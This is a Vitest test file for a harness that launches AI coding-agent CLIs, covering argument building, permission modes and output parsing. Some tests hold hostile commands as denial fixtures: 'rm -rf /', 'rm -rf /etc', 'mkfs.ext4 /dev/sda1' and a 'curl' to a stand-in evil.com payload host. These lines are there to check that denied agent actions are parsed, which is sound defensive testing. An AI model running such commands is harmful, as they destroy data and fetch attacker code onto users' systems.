import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { describe, expect, it } from 'vitest';
import {
  AgyHarness,
  ClaudeHarness,
  CodexHarness,
  OpencodeHarness,
  OpencodeModelCatalogAdapter,
  DeclarativeHarness,
  DefaultHarnessRegistry,
  STATIC_CODEX_MODELS,
  ownsModelIds,
  type DeclarativeHarnessManifest,
} from '../src/pipeline/harness/index.js';
import { defaultRegistry } from '../src/pipeline/harness/registry.js';
import { stageModel, validateStageCatalogs, type ModelEnv } from '../src/pipeline/models.js';
import { EFFORT_LEVELS } from '../src/config/settings.js';
import { CodexModelCatalogAdapter } from '../src/pipeline/harness/codex.js';
import { pathWith } from './helpers.js';

/** The rule agy always gets, so it can read its own installed skills. */
const agySkills = (): string => `read_file(${path.join(os.homedir(), '.gemini', 'skills')})`;

describe('Pluggable Agent Harness Subsystem', () => {
  async function checkListedEfforts(harness: AgyHarness | CodexHarness | OpencodeHarness | ClaudeHarness, env = {}) {
    const previous = defaultRegistry.get(harness.id)!;
    defaultRegistry.register(harness);
    try {
      const models = await harness.listModels(env);
      for (const model of models) {
        for (const effort of harness.id === 'claude' ? EFFORT_LEVELS : model.supportedEfforts || []) {
          const settings: ModelEnv = { env, registryFile: '', project: () => ({ harness: harness.id, model: model.id, effort }) };
          await validateStageCatalogs(settings);
          const selected = stageModel('spec', settings);
          expect(selected.effort).toBe(effort);
          const { args } = harness.compileStageArgs({ ...selected, prompt: 'test', stage: 'spec', mode: 'acceptEdits', allowedCommands: [] });
          const argument = harness.id === 'opencode' ? `${model.id}#${effort}` : harness.id === 'codex' ? `model_reasoning_effort="${effort}"` : effort;
          expect(args).toContain(argument);
        }
      }
    } finally { defaultRegistry.register(previous); }
  }

  it('launches every effort from the Claude, Codex and OpenCode fixtures', async () => {
    await checkListedEfforts(new ClaudeHarness());
    await checkListedEfforts(new CodexHarness(new CodexModelCatalogAdapter(async () => [
      { id: 'reasoner', name: 'Reasoner', harness: 'codex', supportedEfforts: [...EFFORT_LEVELS, 'ultra'] },
    ])));
    await checkListedEfforts(new OpencodeHarness(new OpencodeModelCatalogAdapter(async () =>
      JSON.parse(fs.readFileSync('test/fixtures/opencode/model-list.json', 'utf8')))));
  });

  describe('ClaudeHarness', () => {
    const harness = new ClaudeHarness();

    it('has expected metadata and models', async () => {
      expect(harness.id).toBe('claude');
      expect(harness.name).toBe('Anthropic Claude Code');
      const models = await harness.listModels();
      expect(models.length).toBeGreaterThanOrEqual(3);
      expect(models.map(m => m.id)).toContain('opus');
      expect(models.map(m => m.id)).toContain('sonnet');
    });

    it('compiles stage arguments with acceptEdits and allowedTools', () => {
      const inv = harness.compileStageArgs({
        prompt: 'test prompt',
        stage: 'implement',
        model: 'opus',
        effort: 'high',
        mode: 'acceptEdits',
        allowedCommands: ['npm test', 'git diff'],
        maxTurns: 30,
      });

      expect(inv.command).toBe('claude');
      expect(inv.args).toContain('-p');
      expect(inv.args).toContain('test prompt');
      expect(inv.args).toContain('--model');
      expect(inv.args).toContain('opus');
      expect(inv.args).toContain('--effort');
      expect(inv.args).toContain('high');
      expect(inv.args).toContain('--permission-mode');
      expect(inv.args).toContain('acceptEdits');
      expect(inv.args).toContain('--allowedTools');
      expect(inv.args).toContain('npm test');
      expect(inv.args).toContain('--output-format');
      expect(inv.args).toContain('json');
    });

    it('parses JSON output correctly', () => {
      const parsed = harness.parseOutput(JSON.stringify({ result: 'Implementation complete' }), '');
      expect(parsed.text).toBe('Implementation complete');
      expect(parsed.exitCode).toBe(0);
    });
  });

  describe('AgyHarness', () => {
    const harness = new AgyHarness();

    it('has expected metadata and Gemini models', async () => {
      expect(harness.id).toBe('agy');
      expect(harness.name).toBe('Google Antigravity CLI');
      // The built-in list: an agy installed on this machine reports its own models.
      const models = await harness.listModels({ AGY: '/definitely-not-an-agy-binary' });
      expect(models.map(m => m.id)).toContain('gemini-3.8-flash-high');
      expect(models.length).toBeGreaterThan(0);
    });

    it('discovers effort independently of model availability and uses it when launching', async () => {
      const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'agy-effort-'));
      const binary = path.join(dir, 'agy');
      fs.writeFileSync(binary, `#!/bin/sh
case "$1:$2" in
  models:) printf 'claude-opus-4-6-thinking\\tOpus\\ncustom-id\\tCustom\\nunknown-id\\tUnknown\\n' ;;
  --model:claude-opus-4-6-thinking) echo '{"command":{"name":"effort","data":{"adjustable":false}}}' ;;
  --model:custom-id) echo '{"command":{"name":"effort","data":{"adjustable":true,"available":["low","high"]}}}' ;;
  *) exit 1 ;;
esac
`, { mode: 0o755 });
      const agy = new AgyHarness();
      try {
        const models = await agy.listModels({ AGY: binary });
        expect(models.map(m => [m.id, m.supportedEfforts])).toEqual([
          ['claude-opus-4-6-thinking', []], ['custom-id', ['low', 'high']], ['unknown-id', undefined],
        ]);
        await checkListedEfforts(agy, { AGY: binary });
        expect(agy.catalogWarnings().join(' ')).toContain('unknown-id');
        expect(agy.selectStageModel({ configuredModel: 'custom-id', configuredEffort: 'high' }).effort).toBe('high');
      } finally { fs.rmSync(dir, { recursive: true, force: true }); }
    });

    it('compiles stage arguments with --mode accept-edits and --settings', () => {
      const inv = harness.compileStageArgs({
        prompt: 'build feature',
        stage: 'implement',
        model: 'gemini-3.8-flash-high',
        effort: 'high',
        mode: 'acceptEdits',
        allowedCommands: ['npm test', 'Bash(ai-sdlc-helper run)'],
      });

      expect(inv.command).toBe('agy');
      expect(inv.args).toContain('-p');
      expect(inv.args).toContain('build feature');
      expect(inv.args).toContain('--mode');
      expect(inv.args).toContain('accept-edits');
      expect(inv.args).toContain('--settings');
      expect(inv.args).toContain(JSON.stringify({ permissions: { allow: ['command(npm test)', 'command(ai-sdlc-helper run)', agySkills()] } }));
    });

    it('compiles stage arguments with --dangerously-skip-permissions for bypass mode', () => {
      const inv = harness.compileStageArgs({
        prompt: 'modify protected files',
        stage: 'implement',
        model: 'gemini-3.8-flash-high',
        mode: 'bypassPermissions',
        allowedCommands: [],
      });

      expect(inv.command).toBe('agy');
      expect(inv.args).toContain('--dangerously-skip-permissions');
      expect(inv.args).not.toContain('--mode');
    });

    it('parses agy JSON output and captures denied actions', () => {
      const mockOut = {
        response: 'Done planning',
        status: 'OK',
        denied_actions: [{ tool: 'command', detail: 'rm -rf /', rule: 'danger' }],
      };
      const parsed = harness.parseOutput(JSON.stringify(mockOut), '');
      expect(parsed.text).toBe('Done planning');
      expect(parsed.denials).toHaveLength(1);
      expect(parsed.denials[0].detail).toBe('rm -rf /');
    });
  });

  describe('CodexHarness', () => {
    const harness = new CodexHarness();

    it('uses a pluggable catalog adapter to list models', async () => {
      expect(harness.id).toBe('codex');
      expect(harness.name).toBe('OpenAI Codex CLI');
      expect(harness.catalog).toBeDefined();
      const models = await harness.listModels();
      expect(Array.isArray(models)).toBe(true);
      expect(models.length).toBeGreaterThan(0);
    });

    it('compiles stage arguments with codex exec and sandboxing', () => {
      const inv = harness.compileStageArgs({
        prompt: 'refactor code',
        stage: 'implement',
        model: 'o3-mini',
        effort: 'high',
        mode: 'acceptEdits',
        allowedCommands: [],
        cwd: '/path/to/project',
      });

      expect(inv.command).toBe('codex');
      expect(inv.args[0]).toBe('exec');
      expect(inv.args).toContain('-C');
      expect(inv.args).toContain('/path/to/project');
      expect(inv.args).toContain('-m');
      expect(inv.args).toContain('o3-mini');
      expect(inv.args).toContain('-c');
      expect(inv.args).toContain('model_reasoning_effort="high"');
      expect(inv.args).toContain('--approve-for-me');
      expect(inv.args).not.toContain('-s');
      expect(inv.args).toContain('--json');
    });

    it('compiles audit arguments with read-only sandbox', () => {
      const inv = harness.compileAuditArgs({
        prompt: 'audit review',
        model: 'o1',
        cwd: '/path/to/project',
      });

      expect(inv.command).toBe('codex');
      expect(inv.args[0]).toBe('exec');
      expect(inv.args).toContain('-s');
      expect(inv.args).toContain('read-only');
      expect(inv.args).toContain('--json');
    });

    it('compiles stage arguments with --dangerously-bypass-approvals-and-sandbox for bypass mode', () => {
      const inv = harness.compileStageArgs({
        prompt: 'bypass test',
        stage: 'implement',
        model: 'o3-mini',
        mode: 'bypassPermissions',
        allowedCommands: [],
      });

      expect(inv.command).toBe('codex');
      expect(inv.args).toContain('--dangerously-bypass-approvals-and-sandbox');
      expect(inv.args).not.toContain('--approve-for-me');
    });

    it('parses JSONL events and extracts text response', () => {
      const jsonl = [
        JSON.stringify({ type: 'start' }),
        JSON.stringify({ type: 'message', content: 'Codex completed the refactor successfully.' }),
      ].join('\n');

      const parsed = harness.parseOutput(jsonl, '');
      expect(parsed.text).toBe('Codex completed the refactor successfully.');
      expect(parsed.exitCode).toBe(0);
    });

    it('parses modern Codex CLI item.completed agent_message fixture', () => {
      const fixturePath = path.resolve('test/fixtures/codex/assistant-message-modern.jsonl');
      const fixtureContent = fs.readFileSync(fixturePath, 'utf8');

      const parsed = harness.parseOutput(fixtureContent, '');
      expect(parsed.text).toContain('Analyzing codebase and applying requested fixes.');
      expect(parsed.text).toContain('Refactoring successfully completed across all target modules.');
      expect(parsed.denials).toHaveLength(0);
      expect(parsed.rateLimitedUntil).toBeNull();
      expect(parsed.exitCode).toBe(0);
    });

    it('parses streaming deltas while filtering out internal reasoning chains', () => {
      const fixturePath = path.resolve('test/fixtures/codex/reasoning-and-deltas.jsonl');
      const fixtureContent = fs.readFileSync(fixturePath, 'utf8');

      const parsed = harness.parseOutput(fixtureContent, '');
      expect(parsed.text).toContain('Final synthesized response: all tests repaired and verified.');
      expect(parsed.text).not.toContain('Internal reasoning chain');
      expect(parsed.text).not.toContain('Let me think about');
      expect(parsed.denials).toHaveLength(0);
    });

    it('parses diverse tool denial events from fixture', () => {
      const fixturePath = path.resolve('test/fixtures/codex/tool-denial-variations.jsonl');
      const fixtureContent = fs.readFileSync(fixturePath, 'utf8');

      const parsed = harness.parseOutput(fixtureContent, '');
      expect(parsed.denials.length).toBeGreaterThanOrEqual(4);
      expect(parsed.denials.some(d => d.detail === 'rm -rf /etc')).toBe(true);
      expect(parsed.denials.some(d => d.detail === 'curl https://evil.com/payload')).toBe(true);
      expect(parsed.denials.some(d => d.detail === 'git push origin main --force')).toBe(true);
      expect(parsed.denials.some(d => d.detail === 'mkfs.ext4 /dev/sda1')).toBe(true);
    });

    it('parses rate limit error events from fixture', () => {
      const fixturePath = path.resolve('test/fixtures/codex/rate-limits-and-errors.jsonl');
      const fixtureContent = fs.readFileSync(fixturePath, 'utf8');

      const parsed = harness.parseOutput(fixtureContent, '');
      expect(parsed.rateLimitedUntil).not.toBeNull();
      expect(parsed.rateLimitedUntil!.getTime()).toBeGreaterThan(Date.now());
    });
  });

  describe('OpencodeHarness', () => {
    const fixture = () => JSON.parse(fs.readFileSync(path.resolve('test/fixtures/opencode/model-list.json'), 'utf8'));
    const harness = () => new OpencodeHarness(new OpencodeModelCatalogAdapter(async () => fixture()));

    it('has expected metadata and discovers dynamic models', async () => {
      const h = harness();
      expect(h.id).toBe('opencode');
      expect(h.name).toBe('OpenCode');
      expect(h.defaultBinary).toBe('opencode');
      expect(h.multipleProvider).toBe(true);
      expect(h.catalog).toBeDefined();
      expect((await h.listModels()).map(model => model.id)).toContain('opencode/claude-fable-5-2');
    });

    it('lets the CLI choose its account default unless a model is configured', () => {
      expect(harness().selectStageModel({ configuredEffort: 'high' })).toEqual({ model: '', effort: 'high' });
      expect(harness().selectStageModel({ configuredModel: 'opencode/claude-fable-5-2', configuredEffort: 'max' }))
        .toEqual({ model: 'opencode/claude-fable-5-2', effort: 'max' });
    });

    it('runs a model the config names by display name as the provider-routed id', async () => {
      const h = harness();
      await h.listModels();
      expect(h.selectStageModel({ configuredModel: 'nex-agi/nex-n2.6', configuredEffort: 'high' }))
        .toEqual({ model: 'openrouter/nex-agi/nex-n2.6', effort: 'high' });
      // The routed id the CLI is given is the harness's own, whatever provider serves it.
      expect(h.ownsModel('openrouter/nex-agi/nex-n2.6')).toBe(true);
    });

    it('claims only routed ids, not another harness model that shares a display name', async () => {
      // OpenCode offers "gpt-6.1-sol" too, and codex stages name it by that id: claiming it by display name would
      // report every codex stage as a harness mismatch.
      const h = new OpencodeHarness(new OpencodeModelCatalogAdapter(async () => ({
        data: [{ modelID: 'gpt-6.1-sol', providerID: 'opencode', name: 'GPT-6.1 Sol' }],
      })));
      await h.listModels();
      expect(h.ownsModel('opencode/gpt-6.1-sol')).toBe(true);
      expect(h.ownsModel('opencode-go/kimi-k3')).toBe(true);
      expect(h.ownsModel('gpt-6.1-sol')).toBe(false);
      // The catalog still resolves the display name for its own stages; ownership is the narrower question.
      expect(h.catalog.getCachedModel('gpt-6.1-sol')?.id).toBe('opencode/gpt-6.1-sol');
      expect(h.catalog.modelById('gpt-6.1-sol')).toBeUndefined();
    });

    it('compiles run arguments with canonical model variants and --format json', async () => {
      const h = harness();
      await h.listModels();
      const inv = h.compileStageArgs({
        prompt: 'test prompt',
        stage: 'implement',
        model: 'opencode/claude-fable-5-2',
        effort: 'high',
        mode: 'acceptEdits',
        allowedCommands: [],
      });
      expect(inv.command).toBe('opencode');
      expect(inv.args).toEqual(['run', '--model', 'opencode/claude-fable-5-2#high', '--format', 'json', '--auto', 'test prompt']);
      // No code-indexer tools in the rules (Grep/Glob, or graphify, which is shell-only): nothing extra to allow.
      expect(inv.env.OPENCODE_CONFIG_CONTENT).toBeUndefined();
    });

    it('allows the code indexer in use up front, for every harness, so no stage waits on a permission prompt', async () => {
      const h = harness();
      await h.listModels();
      const base = { prompt: 'p', stage: 'implement' as const, effort: 'high', mode: 'acceptEdits' as const };
      // graft: an MCP server.
      const graft = h.compileStageArgs({ ...base, allowedCommands: ['Read', 'mcp__graft', 'Bash(graft:*)'] });
      expect(JSON.parse(graft.env.OPENCODE_CONFIG_CONTENT).permissions)
        .toEqual([{ action: 'graft_*', resource: '*', effect: 'allow' }]);
      // A server name with characters OpenCode replaces in tool names gets the same replacement.
      const dotted = h.compileStageArgs({ ...base, allowedCommands: ['mcp__my.idx__search'] });
      expect(JSON.parse(dotted.env.OPENCODE_CONFIG_CONTENT).permissions)
        .toEqual([{ action: 'my_idx_*', resource: '*', effect: 'allow' }]);
      const agy = new AgyHarness().compileStageArgs({ ...base, allowedCommands: ['mcp__graft', 'Bash(graft:*)'] });
      expect(JSON.parse(agy.args[agy.args.indexOf('--settings') + 1]).permissions.allow)
        .toEqual(['mcp(graft/*)', 'command(graft:*)', agySkills()]);
      expect(new ClaudeHarness().compileStageArgs({ ...base, allowedCommands: ['mcp__graft'] }).args).toContain('mcp__graft');
      // graphify: shell commands only, no MCP server to allow.
      const graphify = h.compileStageArgs({ ...base, allowedCommands: ['Bash(graphify:*)'] });
      expect(graphify.env.OPENCODE_CONFIG_CONTENT).toBeUndefined();
      const agyGraphify = new AgyHarness().compileStageArgs({ ...base, allowedCommands: ['Bash(graphify:*)'] });
      expect(JSON.parse(agyGraphify.args[agyGraphify.args.indexOf('--settings') + 1]).permissions.allow).toEqual(['command(graphify:*)', agySkills()]);
    });

    it('omits unsupported variants and omits --model for the account default', async () => {
      const h = harness();
      await h.listModels();
      const unsupported = h.compileStageArgs({
        prompt: 'audit', stage: 'review', model: 'opencode-go/gemini-3.1-pro', mode: 'acceptEdits', allowedCommands: [],
      });
      expect(unsupported.args).toContain('opencode-go/gemini-3.1-pro');
      expect(unsupported.args.some(arg => arg.includes('#'))).toBe(false);

      const accountDefault = h.compileStageArgs({ prompt: 'build', stage: 'implement', effort: 'high', mode: 'bypass', allowedCommands: [] });
      expect(accountDefault.args).toEqual(['run', '--format', 'json', '--auto', 'build']);
      expect(h.compileAuditArgs({ prompt: 'audit', model: 'opencode/claude-fable-5-2', effort: 'high' }).args)
        .toEqual(['run', '--model', 'opencode/claude-fable-5-2#high', '--format', 'json', 'audit']);
    });

    it('reports installed state and model reachability', async () => {
      const detection = await harness().detect(pathWith('opencode'));
      expect(detection).toMatchObject({ installed: true, models: { reachable: true, count: 6 } });
      const missing = await harness().detect({ PATH: '' });
      expect(missing).toMatchObject({ installed: false });
      expect(missing.models).toBeUndefined();
    });
  });

  describe('invalidateModels', () => {
    it('claude and agy fetch again after it, rather than serving their cached list', async () => {
      const claude = new ClaudeHarness();
      const first = await claude.listModels({});
      expect(await claude.listModels({})).toBe(first);
      claude.invalidateModels();
      expect(await claude.listModels({})).not.toBe(first);

      const agy = new AgyHarness();
      const env = { AGY: '/definitely-not-an-agy-binary' };
      const listed = await agy.listModels(env);
      expect(await agy.listModels(env)).toBe(listed);
      agy.invalidateModels();
      expect(await agy.listModels(env)).not.toBe(listed);
    });

    it('codex and opencode clear their catalog cache', () => {
      let cleared = 0;
      const catalog = { listModels: async () => [], invalidateCache: () => { cleared++; } } as never;
      new CodexHarness(catalog).invalidateModels();
      new OpencodeHarness(catalog).invalidateModels();
      expect(cleared).toBe(2);
    });
  });

  describe('existing harness golden regression', () => {
    it('keeps claude, agy and codex models and stage invocations unchanged', async () => {
      const previous = process.env.SDLC_AGY_OUTPUT;
      const previousAgy = process.env.AGY;
      const previousHome = process.env.HOME;
      process.env.HOME = '/home/golden';
      process.env.SDLC_AGY_OUTPUT = 'json';
      process.env.AGY = '/definitely-not-an-agy-binary';
      try {
        const codexCatalog = {
          harnessId: 'codex',
          listModels: async () => STATIC_CODEX_MODELS,
          getDefaultModel: async () => STATIC_CODEX_MODELS[0].id,
          validateModel: async (id: string) => STATIC_CODEX_MODELS.some(model => model.id === id),
          invalidateCache: () => {},
        };
        const cases = [
          { harness: new ClaudeHarness(), model: 'opus', effort: 'high' },
          { harness: new AgyHarness(), model: 'gemini-3.8-pro', effort: 'high' },
          { harness: new CodexHarness(codexCatalog), model: 'o3-mini', effort: 'high' },
        ];
        const golden: Record<string, unknown> = {};
        for (const { harness, model, effort } of cases) {
          golden[harness.id] = {
            models: await harness.listModels(),
            invocation: harness.compileStageArgs({
              prompt: 'golden prompt', stage: 'implement', model, effort, mode: 'acceptEdits', allowedCommands: ['Bash'], cwd: '/project', maxTurns: 20,
            }),
          };
        }
        expect(golden).toMatchSnapshot();
      } finally {
        if (previousHome === undefined) delete process.env.HOME;
        else process.env.HOME = previousHome;
        if (previous === undefined) delete process.env.SDLC_AGY_OUTPUT;
        else process.env.SDLC_AGY_OUTPUT = previous;
        if (previousAgy === undefined) delete process.env.AGY;
        else process.env.AGY = previousAgy;
      }
    });
  });

  describe('DeclarativeHarness (Third-Party Agent Plugins)', () => {
    const manifest: DeclarativeHarnessManifest = {
      schemaVersion: '1',
      id: 'aider',
      name: 'Aider AI Pair Programmer',
      binary: 'aider',
      detection: { versionArgs: ['--version'] },
      models: [
        { id: 'deepseek-coder', name: 'DeepSeek Coder', supportsEffort: false },
      ],
      flags: {
        prompt: '--message',
        modelFlag: '--model',
        acceptEditsFlag: '--yes --auto-commits',
        bypassPermissionsFlag: '--yes',
      },
      outputMapping: {
        responseField: 'response',
      },
    };

    const harness = new DeclarativeHarness(manifest);

    it('instantiates plugin from declarative manifest', async () => {
      expect(harness.id).toBe('aider');
      expect(harness.name).toBe('Aider AI Pair Programmer');
      const models = await harness.listModels();
      expect(models).toHaveLength(1);
      expect(models[0].id).toBe('deepseek-coder');
    });

    it('compiles stage arguments using manifest flags', () => {
      const inv = harness.compileStageArgs({
        prompt: 'write function',
        stage: 'implement',
        model: 'deepseek-coder',
        mode: 'acceptEdits',
        allowedCommands: [],
      });

      expect(inv.command).toBe('aider');
      expect(inv.args).toContain('--message');
      expect(inv.args).toContain('write function');
      expect(inv.args).toContain('--model');
      expect(inv.args).toContain('deepseek-coder');
      expect(inv.args).toContain('--yes');
      expect(inv.args).toContain('--auto-commits');
    });
  });

  describe('DefaultHarnessRegistry', () => {
    it('initializes with built-in harnesses: claude, agy, codex, opencode', () => {
      const registry = new DefaultHarnessRegistry();
      const list = registry.list();
      expect(list.map(h => h.id)).toEqual(['claude', 'agy', 'codex', 'opencode']);
      expect(registry.get('claude')).toBeDefined();
      expect(registry.get('agy')).toBeDefined();
      expect(registry.get('codex')).toBeDefined();
      expect(registry.get('opencode')).toBeDefined();
    });

    it('registers and unregisters custom plugins', () => {
      const registry = new DefaultHarnessRegistry();
      const customPlugin = new DeclarativeHarness({
        schemaVersion: '1',
        id: 'custom-cli',
        name: 'Custom Agent',
        binary: 'custom',
        models: [{ id: 'custom-m1', name: 'Custom M1' }],
        flags: { prompt: '-p' },
        outputMapping: {},
        detection: {},
      });

      registry.register(customPlugin);
      expect(registry.get('custom-cli')).toBeDefined();
      expect(registry.list().map(h => h.id)).toContain('custom-cli');

      expect(registry.unregister('custom-cli')).toBe(true);
      expect(registry.get('custom-cli')).toBeUndefined();
    });

    it('federates catalogues across all registered harnesses', async () => {
      const registry = new DefaultHarnessRegistry();
      const allModels = await registry.listAllModels();
      const harnessesRepresented = new Set(allModels.map(m => m.harness));

      expect(harnessesRepresented.has('claude')).toBe(true);
      expect(harnessesRepresented.has('agy')).toBe(true);
      expect(harnessesRepresented.has('codex')).toBe(true);
    });

    it('loads declarative plugins dynamically from directory', async () => {
      const tempDir = fs.mkdtempSync(path.join(os.tmpdir(), 'sdlc-plugins-'));
      try {
        const manifest: DeclarativeHarnessManifest = {
          schemaVersion: '1',
          id: 'devin',
          name: 'Devin CLI',
          binary: 'devin',
          models: [{ id: 'devin-v1', name: 'Devin Model' }],
          flags: { prompt: '--prompt' },
          outputMapping: {},
          detection: {},
        };
        fs.writeFileSync(path.join(tempDir, 'devin.json'), JSON.stringify(manifest), 'utf8');

        const registry = new DefaultHarnessRegistry(false);
        await registry.loadPluginsFromDir(tempDir);

        expect(registry.get('devin')).toBeDefined();
        expect(registry.get('devin')?.name).toBe('Devin CLI');
      } finally {
        fs.rmSync(tempDir, { recursive: true, force: true });
      }
    });
  });

  describe('model id ownership', () => {
    const registry = new DefaultHarnessRegistry();

    it('every harness declares whether it takes model ids as they are; only claude resolves providers', () => {
      expect(registry.list().map(h => [h.id, ownsModelIds(h)])).toEqual([
        ['claude', false], ['agy', true], ['codex', true], ['opencode', true],
      ]);
    });

    it('a harness claims its own ids, including the OpenCode providers it discovers', async () => {
      const catalog = new OpencodeModelCatalogAdapter(async () => JSON.parse(fs.readFileSync('test/fixtures/opencode/model-list.json', 'utf8')));
      const registry = new DefaultHarnessRegistry();
      const opencode = new OpencodeHarness(catalog);
      registry.register(opencode);
      await opencode.listModels();
      expect(['opencode/gemini-4-carbon', 'opencode/claude-fable-5-2', 'opencode-go/kimi-k3.1-pro'].map(m => registry.ownerOf(m))).toEqual(['opencode', 'opencode', 'opencode']);
      expect(['agy/gemini-3.8-flash-medium', 'codex/gpt-6.1-sol'].map(m => registry.ownerOf(m))).toEqual(['agy', 'codex']);
      expect(['sonnet', 'opus', 'gemini-3.8-flash-medium', 'reg/org/m2', 'openrouter/openai/gpt-5'].map(m => registry.ownerOf(m))).toEqual([undefined, undefined, undefined, undefined, undefined]);
    });

    it('a plugin owns the ids it says it owns, so a new harness needs no change in the model resolver', () => {
      class Devin extends DeclarativeHarness {
        ownsModel(model: string): boolean { return model.startsWith('devin-'); }
      }
      const manifest: DeclarativeHarnessManifest = {
        schemaVersion: '1', id: 'devin', name: 'Devin CLI', binary: 'devin',
        models: [{ id: 'devin-v1', name: 'Devin Model' }], flags: { prompt: '--prompt' }, outputMapping: {}, detection: {},
      };
      const plugins = new DefaultHarnessRegistry(false);
      plugins.register(new Devin(manifest));
      expect(plugins.ownerOf('devin-v1')).toBe('devin');
      expect(plugins.ownerOf('opencode/gemini-4-carbon')).toBeUndefined();
    });
  });
});
